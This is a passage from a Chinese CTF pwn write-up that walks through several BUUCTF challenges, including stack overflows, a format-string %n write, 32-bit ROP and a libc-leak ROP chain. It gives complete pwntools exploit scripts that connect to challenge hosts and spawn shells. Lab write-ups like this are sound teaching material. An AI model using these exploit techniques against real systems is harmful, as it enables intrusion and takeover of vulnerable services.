-000000000000004C                 db ? ; undefined
-000000000000004B                 db ? ; undefined
-000000000000004A                 db ? ; undefined
-0000000000000049                 db ? ; undefined
-0000000000000048                 db ? ; undefined
-0000000000000047                 db ? ; undefined
-0000000000000046                 db ? ; undefined
-0000000000000045                 db ? ; undefined
-0000000000000044                 db ? ; undefined
-0000000000000043                 db ? ; undefined
-0000000000000042                 db ? ; undefined
-0000000000000041                 db ? ; undefined
-0000000000000040                 db ? ; undefined
-000000000000003F                 db ? ; undefined
-000000000000003E                 db ? ; undefined
-000000000000003D                 db ? ; undefined
-000000000000003C                 db ? ; undefined
-000000000000003B                 db ? ; undefined
-000000000000003A                 db ? ; undefined
-0000000000000039                 db ? ; undefined
-0000000000000038                 db ? ; undefined
-0000000000000037                 db ? ; undefined
-0000000000000036                 db ? ; undefined
-0000000000000035                 db ? ; undefined
-0000000000000034                 db ? ; undefined
-0000000000000033                 db ? ; undefined
-0000000000000032                 db ? ; undefined
-0000000000000031                 db ? ; undefined
-0000000000000030                 db ? ; undefined
-000000000000002F                 db ? ; undefined
-000000000000002E                 db ? ; undefined
-000000000000002D                 db ? ; undefined
-000000000000002C                 db ? ; undefined
-000000000000002B                 db ? ; undefined
-000000000000002A                 db ? ; undefined
-0000000000000029                 db ? ; undefined
-0000000000000028                 db ? ; undefined
-0000000000000027                 db ? ; undefined
-0000000000000026                 db ? ; undefined
-0000000000000025                 db ? ; undefined
-0000000000000024                 db ? ; undefined
-0000000000000023                 db ? ; undefined
-0000000000000022                 db ? ; undefined
-0000000000000021                 db ? ; undefined
-0000000000000020                 db ? ; undefined
-000000000000001F                 db ? ; undefined
-000000000000001E                 db ? ; undefined
-000000000000001D                 db ? ; undefined
-000000000000001C                 db ? ; undefined
-000000000000001B                 db ? ; undefined
-000000000000001A                 db ? ; undefined
-0000000000000019                 db ? ; undefined
-0000000000000018                 db ? ; undefined
-0000000000000017                 db ? ; undefined
-0000000000000016                 db ? ; undefined
-0000000000000015                 db ? ; undefined
-0000000000000014                 db ? ; undefined
-0000000000000013                 db ? ; undefined
-0000000000000012                 db ? ; undefined
-0000000000000011                 db ? ; undefined
-0000000000000010                 db ? ; undefined
-000000000000000F                 db ? ; undefined
-000000000000000E                 db ? ; undefined
-000000000000000D                 db ? ; undefined
-000000000000000C                 db ? ; undefined
-000000000000000B                 db ? ; undefined
-000000000000000A                 db ? ; undefined
-0000000000000009                 db ? ; undefined
-0000000000000008                 db ? ; undefined
-0000000000000007                 db ? ; undefined
-0000000000000006                 db ? ; undefined
-0000000000000005                 db ? ; undefined
-0000000000000004                 db ? ; undefined
-0000000000000003                 db ? ; undefined
-0000000000000002                 db ? ; undefined
-0000000000000001                 db ? ; undefined
+0000000000000000  s              db 8 dup(?)
+0000000000000008  r              db 8 dup(?)
+0000000000000010
+0000000000000010 ; end of stack variables
```

貌似可以构成栈溢出？提前算一下，从buf到r共有8*16+8=136

Shift+F12打开string窗口，一键找出所有的字符串，找找它的后门函数

![](./images/61.webp)

诶，有/bin/sh，点进去，Ctrl+x，确定

![](./images/62.webp)

后门函数找到

直接构造exp

![](./images/63.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",27269)

#定义 payload
payload = b'a' * 136 + p64(0x400596)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

常规，直接得出flag

（注：这里有flag和flag.txt，俩都可以得出flag）

![](./images/64.webp)

# 7、第五空间2019 决赛 PWN5（格式化字符串任意写）

## 题目

![](./images/65.webp)

## 做法

开虚拟机，checksec

![](./images/66.webp)

32位，注意栈保护已经开了

扔进IDA（32位），找到main，F5反编译

![](./images/67.webp)

一连串代码，先放一边，Shift+F12打开string窗口，看看有啥能用的

![](./images/68.webp)

有system和/bin/sh，但是都没啥用，这俩都在main里

那就乖乖回到main分析代码吧

![](./images/67.webp)

看了一下，就是打开一个文件从里面读取随机数（第18行），然后放进一个地址（第19行），然后到下面第26行的 if 表示如果我们输入的密码等于第19行地址里的内容，他就把权限给我们

经典的格式化字符串题目：

看到第23行 printf(&buf);

这里程序直接把用户输入的 `buf` 作为格式化字符串传给 `printf`，而不是使用 `printf("%s", buf)`，因此存在格式化字符串漏洞。结合后面程序会将输入的密码与随机数进行比较，我们可以考虑利用格式化字符串漏洞泄露或修改这个随机数，从而通过校验

先nc测试一下，随便输点东西进去，反正都是错的

![](./images/69.webp)

然后，我们退出，再nc一遍（我们用 这种题目 的 常规做法 做一下）

![](./images/70.webp)

先测试一下我们输入的值被存放到哪

代码如下（%p/%x输入的个数看情况写，尽可能写多点，不然没到我们输入的值存放的位置就又要重测一次）

（下面的方式都是可以的，自己灵活运用一下吧，然后因为%p可以不用考虑位数区别，尽量用%p来测）

```
aaaa %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p
AAAA.%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x
#这些空格，逗号，句号都只是为了让输出结果更易读
#分隔符本身不会影响 printf 函数对格式化说明符的处理，只是在输出时起到分隔不同输出值的作用。
#aaaa可替换成任意其他字符，但是输入的都得一样，方便找到我们输入的值在哪，输入个数需要注意
```

（注：本题觉得迷惑的移步至下面《补充》）

我们从他返回的aaaa后的0xffd611f8（为第1）起数，到0x61616161（为第10）止——这就是我们输入的值存放的位置（第10位）（aaaa嘛，四个一样的，对应下去四个一样的也就只有0x61616161）

【注：“(nil)” 是一个表示空值的占位符，因此也算一个】

测试完毕，Ctrl+c断开连接，我们开始构造exp

![](./images/71.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",26756)

#定义 payload
payload = p32(0x804C044) + b'%10$n'

#接收
r.recvuntil('your name:')

#发送payload
r.sendline(payload)

#接收
r.recvuntil('your passwd:')

#发送payload
r.sendline(str(4))

#获取靶机交互式终端：
r.interactive()
```

常规，得出flag——flag{3c562253-d23b-4f60-94c4-f228f4813f40}

![](./images/72.webp)

## 补充：

### 1、格式化字符串的格式化说明符

这里主要讨论 `printf` 里的格式化字符串用法

`%d`：用于输出十进制整数

`%x`：用于输出十六进制整数，字母为小写。它通常按 4 字节整数输出，所以在 32 位程序中比较常用；如果在 64 位程序中用 `%x` 泄露地址，可能只能看到地址的低 4 字节，看不到完整的高位部分。

`%p`：用于输出指针的值，通常以十六进制形式显示。

`%x`、`%p`：在格式化字符串漏洞中，可以用来获取对应位置上存储的十六进制数值，从而查看自己输入的值在参数中的位置

二者的区别是：`%x` 通常按普通十六进制整数输出，`%p` 通常按指针地址的形式输出
在本题这种 32 位程序中，用 `%x` 或 `%p` 都可以帮助我们观察栈上的数据，判断我们输入的内容位于第几个参数位置

`%s`：用于输出字符串。

在格式化字符串漏洞中，`%s` 会把对应参数当作一个地址，然后从这个地址开始读取字符串内容，直到遇到字符串结束符 `'\0'` 为止
因此 `%s` 可以用来读取某个地址处的字符串内容，但要注意有零截断：如果读取到的字符串中间包含 `'\0'`，输出会在该位置停止
另外，如果对应参数不是一个合法地址，程序可能会崩溃

`%n`：不会输出任何内容，而是会把“到目前为止已经输出的字符数量”写入到对应的整数指针参数所指向的内存位置

也就是说，`%n` 的作用不是读取数据，而是写入数据
如果攻击者能够控制 `%n` 对应的指针参数，就可以把字符数量写入到指定地址中，从而修改该地址处原来的内容

在本题中，我们利用的就是 `%n` 的这个特性
程序原本会从文件中读取一个随机数，并把这个随机数保存到某个地址里。后面程序会判断我们输入的密码是否等于这个随机数

在这题的格式化字符串漏洞中我们输入的密码就是字符数量——把原来从文件里抽取的那个 随机数（已经存放到地址里的）改了，因此我们只要输入字符数量就可以满足下面的if语句）

%a$b：表示对栈上第 `a` 个参数进行 `b` 对应的格式化操作

`a` 是一个整数，表示栈上参数的位置索引（从 1 开始计数）

`b`是其他的格式化说明符（如`x`、`s`、`d` 等）可以对栈上第n个参数进行相应占位符的操作

### 2、测试需要用几个字符

本题是 32 位程序，而一个字节是8位，一个字母是一个字节，因此输入几个字母就一目了然了

（其他位的程序同理）

#### 测试方法

![](./images/73.webp)

代码如下（自己看着来输入，不是一下子全输进去的）

```
python3
from pwn import *
print(len(p32(0x804C044)))
# 这里括号里的数不一定非要是程序里的地址，
# 只要是在 p32() 能打包的 32 位范围内即可。
# 这里只是为了测试 len(p32(...)) 的长度，结果为 4。
```

注：0x804C044是main函数中把抽取的随机数传入的对应地址

![](./images/74.webp)

也可以双击进去

![](./images/75.webp)

### 3、利用格式化字符串漏洞绕过随机数验证的原理

格式化字符串漏洞可以让攻击者通过构造特定的输入，实现信息泄露和任意内存写入。攻击者可以利用这个漏洞达成以下目的：

#### 1. 泄露随机数的值

攻击者可以通过构造包含格式化说明符（如 `%x`）的输入，让 `printf` 函数输出栈上的内容，逐步定位并获取存储随机数的内存地址处的值。

例如，攻击者可以输入一系列 `%x` 说明符，像 `AAAA.%x,%x,%x,%x,%x,%x,%x,%x,%x,%x,%x` 等，根据输出结果分析栈上的数据，找到存储随机数的位置并获取其值。

![](./images/76.webp)

#### 2. 绕过密码验证

一旦攻击者获取了随机数的值，就可以在输入密码时，将这个值输入进去，从而通过 `atoi(&nptr) == unk_804C044` 的验证，执行 `system("/bin/sh");` 打开一个 shell。

### 4、exp的逻辑

payload在”your name:“打印出来时输入进去的结果，其实跟上面测试时差不多，就是换了一下而已

这时候会把程序printf回来的aaaa换成0x804C044，栈上第十个参数也变成0x804C044，然后`%10$n` 把**当前已经输出的字符数量**写入到第 10 个参数所指向的地址里

因为这个程序是32位，然后`p32(0x804C044)` 打包后是 4 个字节，这 4 个字节在 `%10$n` 前面，会被 `printf(&buf)` 当作普通字节输出（不一定会在屏幕上显示，但仍会被`printf` 输出并计数），所以 `%n` 统计到的输出数量是 4

这样就 OK 了，前面程序保存的随机数已经被我们通过 `%10$n` 改成了 `4`。后面程序让我们输入密码时，只需要输入 `4` 即可。因为程序读取的是字符串，后面会用 `atoi` 转成整数进行比较，所以 exp 里写成 `r.sendline(str(4))`，也就是发送字符串形式的 `"4"`

#### 再讲细点

程序调用的是：

```
printf(&buf);
```

不是：

```
printf("%s", buf);
```

所以 `printf` 会把整个 `buf` 当成**格式化字符串**来解析。

它解析时有个规则：

```
普通字符 → 直接输出
遇到 %   → 不再当普通字符，而是当格式化说明符解析
```

还有，`p32()` 本身不是发送给程序的内容，它只是脚本里的打包函数。真正进入 `buf` 的是 `p32(0x804C044)` 返回的 4 个字节，即 `\x44\xc0\x04\x08`。这 4 个字节位于 `%10$n` 前面，会被 `printf` 当作普通字节处理，所以执行到 `%10$n` 时，已经输出的字符数量是 4

注意：

```
printf("Hello,");
printf(&buf);
```

这里我们可以看出，我们输入的东西是跟`Hello,`是没关系的，所以前面的`Hello,`是不关%n的事的

注：

有时候我们也会根据十六进制数的位数来判断它最少需要多少 bit 或字节来表示：
1 个十六进制位 = 4 bit = 半字节
2 个十六进制位 = 8 bit = 1 字节

（1）如果你只是看一个十六进制数字本身，比如：

```
0x1
0x22
0x1234
```

问它最少需要多少 bit / 字节表示，那用第一种。

（2）如果它是：

```
函数地址
变量地址
GOT 表地址
返回地址
栈上的指针
payload 里用 p32 / p64 打包的地址
%n 要写入的目标地址
```

那用第二种，看程序是 32 位还是 64 位。

因此，这题我们用第二种

# 8、jarvisoj_level2(32位ROP，read栈溢出)

## 题目

![](./images/77.webp)

## 做法

开虚拟机，checksec

![](./images/78.webp)

32位，没开栈保护

扔进IDA（32位），找到main，F5反编译

![](./images/79.webp)

调用了一个函数vulnerable_function，其他没啥用，点进去

![](./images/80.webp)

也是没啥用，点进buf看下

完整代码，buf对应第9行buf

```
-00000088 ; D/A/*   : change type (data/ascii/array)
-00000088 ; N       : rename
-00000088 ; U       : undefine
-00000088 ; Use data definition commands to create local variables and function arguments.
-00000088 ; Two special fields " r" and " s" represent return address and saved registers.
-00000088 ; Frame size: 88; Saved regs: 4; Purge: 0
-00000088 ;
-00000088
-00000088 buf             db ?
-00000087                 db ? ; undefined
-00000086                 db ? ; undefined
-00000085                 db ? ; undefined
-00000084                 db ? ; undefined
-00000083                 db ? ; undefined
-00000082                 db ? ; undefined
-00000081                 db ? ; undefined
-00000080                 db ? ; undefined
-0000007F                 db ? ; undefined
-0000007E                 db ? ; undefined
-0000007D                 db ? ; undefined
-0000007C                 db ? ; undefined
-0000007B                 db ? ; undefined
-0000007A                 db ? ; undefined
-00000079                 db ? ; undefined
-00000078                 db ? ; undefined
-00000077                 db ? ; undefined
-00000076                 db ? ; undefined
-00000075                 db ? ; undefined
-00000074                 db ? ; undefined
-00000073                 db ? ; undefined
-00000072                 db ? ; undefined
-00000071                 db ? ; undefined
-00000070                 db ? ; undefined
-0000006F                 db ? ; undefined
-0000006E                 db ? ; undefined
-0000006D                 db ? ; undefined
-0000006C                 db ? ; undefined
-0000006B                 db ? ; undefined
-0000006A                 db ? ; undefined
-00000069                 db ? ; undefined
-00000068                 db ? ; undefined
-00000067                 db ? ; undefined
-00000066                 db ? ; undefined
-00000065                 db ? ; undefined
-00000064                 db ? ; undefined
-00000063                 db ? ; undefined
-00000062                 db ? ; undefined
-00000061                 db ? ; undefined
-00000060                 db ? ; undefined
-0000005F                 db ? ; undefined
-0000005E                 db ? ; undefined
-0000005D                 db ? ; undefined
-0000005C                 db ? ; undefined
-0000005B                 db ? ; undefined
-0000005A                 db ? ; undefined
-00000059                 db ? ; undefined
-00000058                 db ? ; undefined
-00000057                 db ? ; undefined
-00000056                 db ? ; undefined
-00000055                 db ? ; undefined
-00000054                 db ? ; undefined
-00000053                 db ? ; undefined
-00000052                 db ? ; undefined
-00000051                 db ? ; undefined
-00000050                 db ? ; undefined
-0000004F                 db ? ; undefined
-0000004E                 db ? ; undefined
-0000004D                 db ? ; undefined
-0000004C                 db ? ; undefined
-0000004B                 db ? ; undefined
-0000004A                 db ? ; undefined
-00000049                 db ? ; undefined
-00000048                 db ? ; undefined
-00000047                 db ? ; undefined
-00000046                 db ? ; undefined
-00000045                 db ? ; undefined
-00000044                 db ? ; undefined
-00000043                 db ? ; undefined
-00000042                 db ? ; undefined
-00000041                 db ? ; undefined
-00000040                 db ? ; undefined
-0000003F                 db ? ; undefined
-0000003E                 db ? ; undefined
-0000003D                 db ? ; undefined
-0000003C                 db ? ; undefined
-0000003B                 db ? ; undefined
-0000003A                 db ? ; undefined
-00000039                 db ? ; undefined
-00000038                 db ? ; undefined
-00000037                 db ? ; undefined
-00000036                 db ? ; undefined
-00000035                 db ? ; undefined
-00000034                 db ? ; undefined
-00000033                 db ? ; undefined
-00000032                 db ? ; undefined
-00000031                 db ? ; undefined
-00000030                 db ? ; undefined
-0000002F                 db ? ; undefined
-0000002E                 db ? ; undefined
-0000002D                 db ? ; undefined
-0000002C                 db ? ; undefined
-0000002B                 db ? ; undefined
-0000002A                 db ? ; undefined
-00000029                 db ? ; undefined
-00000028                 db ? ; undefined
-00000027                 db ? ; undefined
-00000026                 db ? ; undefined
-00000025                 db ? ; undefined
-00000024                 db ? ; undefined
-00000023                 db ? ; undefined
-00000022                 db ? ; undefined
-00000021                 db ? ; undefined
-00000020                 db ? ; undefined
-0000001F                 db ? ; undefined
-0000001E                 db ? ; undefined
-0000001D                 db ? ; undefined
-0000001C                 db ? ; undefined
-0000001B                 db ? ; undefined
-0000001A                 db ? ; undefined
-00000019                 db ? ; undefined
-00000018                 db ? ; undefined
-00000017                 db ? ; undefined
-00000016                 db ? ; undefined
-00000015                 db ? ; undefined
-00000014                 db ? ; undefined
-00000013                 db ? ; undefined
-00000012                 db ? ; undefined
-00000011                 db ? ; undefined
-00000010                 db ? ; undefined
-0000000F                 db ? ; undefined
-0000000E                 db ? ; undefined
-0000000D                 db ? ; undefined
-0000000C                 db ? ; undefined
-0000000B                 db ? ; undefined
-0000000A                 db ? ; undefined
-00000009                 db ? ; undefined
-00000008                 db ? ; undefined
-00000007                 db ? ; undefined
-00000006                 db ? ; undefined
-00000005                 db ? ; undefined
-00000004                 db ? ; undefined
-00000003                 db ? ; undefined
-00000002                 db ? ; undefined
-00000001                 db ? ; undefined
+00000000  s              db 4 dup(?)
+00000004  r              db 4 dup(?)
+00000008
+00000008 ; end of stack variables
```

栈溢出，我们先数一下offset=8* 16+8+4=140

然后我们Shift+F12寻找后门函数

![](./images/81.webp)

这里有system和/bin/sh

我们点进去看看能不能找到被谁调用了，但是最后空手而归，没能找到后门函数

但是有system（左边函数列表的那个`.plt`，不是Shift+F12弹出来的字符串）和/bin/sh，我们可以尝试构建ROP链

exp如下（不懂看《补充》）

![](./images/82.webp)

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29044)

#定义 payload
payload = b'a' * 140 + p32(0x8048320) + p32(0) + p32(0x804A024)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

常规，得出flag

![](./images/83.webp)

## 补充

> 为什么没有现成的后门函数 `backdoor()`，还能执行 `system("/bin/sh")`？

因为**后门函数只是别人提前帮你写好的组合**，没有后门函数时，我们可以自己把这个组合拼出来

程序里有两个零件：

```
system 函数
"/bin/sh" 字符串
```

那我们就自己把它们拼起来，让程序执行：

```
system("/bin/sh");
```

32 位程序里，函数返回时会执行：

```
ret
```

`ret` 的意思是：

```
从栈顶取 4 字节，放进 EIP
然后 CPU 跳到这个地址执行
```

所以如果我们把返回地址覆盖成 `system` 的地址：

```
返回地址 → system 地址
```

函数返回时，程序就会跳到 `system` 执行。

但是 system 还需要参数

`system` 的用法是：

```
system("/bin/sh");
```

它需要一个参数，也就是字符串 `"/bin/sh"` 的地址。

这题是 32 位程序，32 位里函数参数一般放在栈上。

正常调用：

```
system("/bin/sh");
```

进入 `system` 时，栈大概应该长这样：

```
system 返回地址
"/bin/sh" 的地址
```

所以我们构造 payload 时，要把栈摆成这样：

```
system 地址
system 返回地址
"/bin/sh" 字符串地址
```

为什么中间要有 `p32(0)`？

因为 `system` 也是函数，它执行完也要返回。

所以它需要一个返回地址。

进入 `system` 后，它看到的栈应该是：

```
返回地址
第一个参数
```

所以 payload 里必须有：

```
system 地址
system 返回地址
system 参数
```

如果你少写中间的 `p32(0)`：

```
payload = b'a' * 140 + p32(system_addr) + p32(binsh_addr)
```

那进入 `system` 后，`binsh_addr` 会被当成返回地址，而不是参数。

所以中间的：

```
p32(0)
```

只是占位，意思是：

> system 执行完后返回到哪里。

我们主要目的是拿 shell，所以这里一般填  也可以。

在 ELF 程序里，`system` 是 libc 里的函数，不一定真的完整存在于当前程序内部。

当前程序里通常只有一个跳板，叫：

```
system@plt
```

PLT 可以理解成：

> 程序里用来跳到外部库函数的中转站。

比如程序想调用 libc 里的 `system`，它不是直接写 libc 真实地址，而是先调用自己程序里的：

```
system@plt
```

然后 `system@plt` 再通过 GOT / 动态链接机制跳到真正的 libc `system`。

所以：

```
system@plt 是一小段可执行代码
它的作用是跳到真正的 system
```

为什么不能用字符串里的 `system`？

因为你在 IDA 或 `strings` 里看到的 `"system"` 可能只是一个字符串。

比如内存里可能有：

```
"system"
```

它实际内容是：

```
73 79 73 74 65 6d 00s  y  s  t  e  m  \0
```

这只是字符数据，不是代码。

如果你把返回地址改成字符串 `"system"` 的地址，CPU 会跳到那几个字符那里，把字符字节当机器指令执行，大概率直接崩溃。

所以要分清：

```
system@plt 地址 → 是代码地址，可以跳过去执行"system"
字符串地址 → 是数据地址，不能当函数执行
```

那为什么 `/bin/sh` 字符串地址可以用？

因为 `/bin/sh` 不是拿来执行的。

它是拿来当参数的。

`system` 需要的参数是：

```
const char *command
```

也就是一个字符串地址。

所以 `/bin/sh` 的地址可以放在参数位置：

```
p32(0x804A024)
```

意思是告诉 `system`：

```
你的参数字符串在 0x804A024
```

而不是让 CPU 跳到 `/bin/sh` 执行。

所以：

```
system@plt 地址：放在返回地址位置，用来执行
/bin/sh 地址：放在参数位置，传给 system
```

# 9、ciscn_2019_n_8（栈上数据覆盖）

## 题目

![](./images/84.webp)

## 做法

开虚拟机checksec

![](./images/85.webp)

32位，保护开了一堆，但是我们先别慌

扔进IDA（32位），找到main，F5反编译

![](./images/86.webp)

这里的关键判断是 `*(_QWORD *)&var[13] == 17LL`

`var[13]` 表示 `var` 数组的第 14 个元素，因为数组下标从 0 开始，所以它前面有 `var[0]` 到 `var[12]` 共 13 个元素。这里 IDA 中 `var` 被识别为 `_DWORD` / `int` 类型数组，每个元素占 4 字节，因此要先填充 `13 * 4 = 52` 字节，才能到达 `var[13]` 的位置

`_QWORD` 表示 8 字节，所以程序会从 `var[13]` 的位置开始，连续取 8 字节当作一个 64 位整数来和 `17LL` 比较。因此后面要接 `p64(17)`，把整数 17 按 8 字节写进去

`17LL` 里的 `LL` **不是数据内容的一部分**，它只是 C 语言里的**整数类型后缀**

意思是：

> 把数字 `17` 当作 `long long` 类型来处理。

而 `long long` 通常是 **8 字节 / 64 位**。

所以它和前面的：

```
*(_QWORD *)&var[13]
```

是对应的。

`_QWORD` 是 8 字节，`17LL` 也是 8 字节整数常量。程序的意思就是：

```
从 var[13] 开始取 8 字节，判断这个 8 字节整数是不是 17
```

（注：qword全称是Quad Word。2个字节就是1个字(Word)（16位），q就是英文quad-这个词根（意思是4）的首字母，所以它自然是一个Word（2字节) 的四倍，8字节）

exp（仔细看上面这几行分析）

![](./images/87.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29647)

#定义 payload
payload = b'a' * 13 * 4 + p64(17)
#32位是4个字节，64位是8个字节（详看本分类[第五空间2019 决赛]PWN5 1（格式化字符串）的补充2、测试需要用几个字符)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

常规，得出flag

![](./images/88.webp)

# 10、bjdctf_2020_babystack（read栈溢出）

## 题目

![](./images/89.webp)

## 做法

开虚拟机checksec

![](./images/90.webp)

64位，没开栈保护

扔进IDA（64位），找到main，F5反编译

![](./images/91.webp)

没啥东西，点进buf看看（同时注意第8行的nbytes，下面要用到）

![](./images/92.webp)

栈溢出吗？不管了，先数为敬，offset=16-4+8（dq=8）+8-4=24

`buf` 读入的数据长度由 `nbytes` 控制。程序一开始通过 `LODWORD(nbytes) = 0` 把 `nbytes` 初始化为 0，如果不先给它赋值，后面的 `read(0, &buf, nbytes)` 就相当于 `read(0, &buf, 0)`，不会读入我们的 payload

之后程序用 `scanf("%d", &nbytes)` 让我们输入一个数字，这里我们在终端输入的虽然是字符串形式的数字，比如 `"50"`，但因为格式是 `%d`，所以 `scanf` 会把它解析成整数 `50`，并存到 `nbytes` 这个变量里

这样后面的：

```
read(0, &buf, (unsigned int)nbytes);
```

就相当于：

```
read(0, &buf, 50);
```

也就是说，程序会从标准输入读取最多 50 字节，并从 `buf` 所在的位置开始写入

所以我们可以先输入一个较大的数，比如 `50`，让后面的 `read` 读取 50 字节

由于 `buf` 到返回地址只有 24 字节，输入超过 24 字节后就会覆盖返回地址，从而造成栈溢出

需要注意的是，`nbytes` 只是控制 `read` 最多读取多少字节，它不是存放 payload 的地方，真正接收我们第二次输入内容的是 `buf`

虽然 `nbytes` 的位置在 `buf` 后面，溢出过程中可能会被 payload 覆盖掉，但这不影响当前这次 `read`。因为在调用 `read` 时，`nbytes` 的值已经作为第三个参数传进去了，比如已经变成了 `read(0, &buf, 50)`

所以这题的利用流程是：

```
第一次输入：输入 50，控制 nbytes，让 read 能读取足够长的数据
第二次输入：输入真正的 payload，从 buf 开始溢出并覆盖返回地址
```

然后找找后门函数

Shift+F12，看看有啥东西可用

![](./images/93.webp)

一个system，一个/bin/sh

system点进去没东西

/bin/sh点进去，发现后门函数

![](./images/94.webp)

exp

![](./images/95.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29658)

#给nbytes赋值（给值相对大点，太小不行，至少给offset和其原本就有的数据预留点位置）
r.sendline('50')

#定义 payload
payload = b'a' * 24 + p64(0x4006E6)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

常规，得出flag

![](./images/96.webp)

![](./images/97.webp)

# 11、ciscn_2019_c_1（libc地址泄露，64位ROP，gets栈溢出）

## 题目

![](./images/98.webp)

## 做法

开虚拟机checksec

![](./images/99.webp)

64位，没开栈保护

扔进IDA（64位），找到main，F5反编译

![](./images/100.webp)

注：这张图的begin()括起来的东西可以不用看，有时候里面是没有东西的，不要因此影响判断，他的功能只是打印菜单罢了

简单看了一下 main 函数逻辑，真正有用的分支是输入 `1`，这时 `v4 = 1`，程序会进入 `encrypt()` 函数。输入 `2` 只是打印一句提示然后重新回到菜单，输入 `3` 则直接退出，所以这两个分支暂时没有可利用的点，重点看 `encrypt()`

一些可能不懂的点：

`while (1)` 的意思是死循环，条件永远为真

如果没有遇到 `break`、`return` 这类跳出语句，程序执行完内层 `while` 里的代码，到达**内层 while 的右大括号 `}`** 后，就会回到这个内层 `while` 的开头重新执行

`getchar()` 的作用是：

> 从标准输入里读取 **1 个字符**

它通常是用来**吃掉回车换行符 `\n`** 的

下面是encrypt函数的页面

![](./images/101.webp)

只是因为在人群中多看了你一眼——熟悉的gets函数！栈溢出吗？先点进去数数

![](./images/102.webp)

5*16+8=88（注：dw是2字节）

然后出来继续分析

![](./images/101.webp)

这里又看到了一个函数 `strlen()`。`strlen` 的作用是计算字符串的长度，它会从字符串起始位置开始统计字符个数，直到遇到字符串结束符 `'\0'` 为止，并且这个 `'\0'` 本身不计入长度
（注意v0 = (unsigned int)x哦，就是说他最小也就是0，因此我们不需要知道他是多少，我们直接把\0塞进buf第一位，然后他前面没东西读，就返回0了）

然后再下面就是把我们输入的东西加密的过程了，但是我们的脚本不能让它加密，加密了我们的脚本也就被破坏了，没用了，所以我们要让 `strlen(buf)` 返回 0，从而跳过后面的加密循环

然后就没啥信息了，Shift+F12看看有啥可利用的

![](./images/103.webp)

很可惜，我们没有找到有用的东西，怎么办呢

我们可以利用一个程序已经执行过的函数去泄露它的真实地址，然后推测出他的libc版本，再计算出的libc基地址，最后计算出system和/bin/sh的地址，看到这俩熟悉的函数，我们自然而然就想到ROP链了

本题不懂的可以看补充

这个文件是64位的，因此我们需要利用ROPgadget来得出该文件的pop rdi地址

![](./images/104.webp)

代码如下

```
ROPgadget --binary 文件  --only "pop|ret" | grep "rdi"（|后面的是筛选，不要|及后面的内容会弹出很多地址）
```

另外，我们的exp还要使用ret指令地址解决栈对齐问题，因此，我们在原有的基础上去掉（ | grep “rdi”），即可获得其他地址，上面可以当做补充

![](./images/105.webp)

那么，我们该怎么选这个程序已经执行过的函数呢？可以通过下列条件进行筛选

### 选择依据

#### 1. 函数的存在性和稳定性

要确保选择的函数在目标程序里是必然存在的，并且在不同的运行环境下（如不同的输入、不同的运行次数）都会被执行。比如标准库函数，它们在大多数程序中都会被链接和使用，像 `puts`、`printf` 等。

#### 2. 函数调用的可触发性

该函数的调用要能够被轻易触发，也就是说，你要可以通过控制程序的输入或者执行流程来让这个函数被调用。例如，在存在缓冲区溢出漏洞的程序中，你可以通过构造合适的输入来覆盖返回地址，从而劫持程序流程并调用目标函数。

#### 3. 函数地址的可泄露性

函数的调用要能够以某种方式把自身的地址信息泄露出来。常见的做法是利用格式化字符串漏洞，让函数的返回地址或者 GOT（Global Offset Table，全局偏移表）表项的值被输出到程序的输出中。

#### 4. 函数的关联性

选择的函数最好和程序中的其他关键部分（如 libc 库）有紧密的关联。这样，一旦泄露了这个函数的地址，就可以根据这个地址计算出其他函数或者数据结构在内存中的地址，进而实现进一步的利用。

回到IDA，我们要看的是encrypt函数，因为main函数只是输入123选择进入的函数，没啥作用的，真正起作用的还是encrypt函数，可以自行nc测试一下

![](./images/101.webp)

这里，我们看到puts函数非常符合上述条件，就决定是你了！！！

最后，我们再nc测试一下，方便我们写exp

![](./images/106.webp)

至此，我们编写exp

代码如下

```
#导入所需模块
from pwn import*
from LibcSearcher import*

# 设置日志级别为 debug（要测试下面要r.recvline()多少次时可以去掉#观察）
# context.log_level = 'debug'

#与靶机连接
r=remote('node5.buuoj.cn',29683)

#获取ELF文件信息
elf=ELF('/home/ljy/Desktop/Desktop/ciscn_2019_c_1' )

#所需地址
main = 0x400B28         #IDA左边函数窗口自行获取
pop_rdi = 0x400c83
ret = 0x4006b9
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
#在大多数处理未开启 PIE 的 ELF 格式可执行文件的漏洞利用脚本中
#使用 elf.plt['puts'] 和 elf.got['puts'] 来
#获取 puts 函数的 PLT 地址和 GOT 地址是固定且通用的写法，但在特殊情况下可能需要进行调整。

#合适位置进入Encrypt函数
r.sendlineafter('Input your choice!\n','1')

#构建payload
payload = b'\0'+b'a'*(5*16+8-1) #减一是因为前面输入了\0,让strlen(buf) 返回 0，从而跳过加密逻辑，避免 ROP 链被破坏
payload+=p64(pop_rdi)
payload+=p64(puts_got)
payload+=p64(puts_plt)
payload+=p64(main)

#合适位置发送payload
r.sendlineafter('Input your Plaintext to be encrypted\n',payload)

#接收无用信息并舍弃
r.recvline()
r.recvline()

# 接收并解析泄露出来的 puts 真实地址
puts_addr=u64(r.recvuntil(b'\n')[:-1].ljust(8,b'\0'))

#打印puts函数地址
print(hex(puts_addr))
#使用hex()函数来打印puts_addr，主要是为了以十六进制的格式输出地址，要进制统一

# 根据泄露出来的 puts 真实地址，查找/匹配可能的 libc 版本
libc = LibcSearcher('puts',puts_addr)

# 计算 libc 基地址
libc_base = puts_addr - libc.dump('puts')

# libc.dump('xxx') 返回的是 xxx 在 libc 文件中的偏移，不是真实运行地址

# 计算 "/bin/sh" 字符串地址和 system 函数地址
binsh = libc_base+libc.dump('str_bin_sh')
system = libc_base+libc.dump('system')

#合适位置进入Encrypt函数
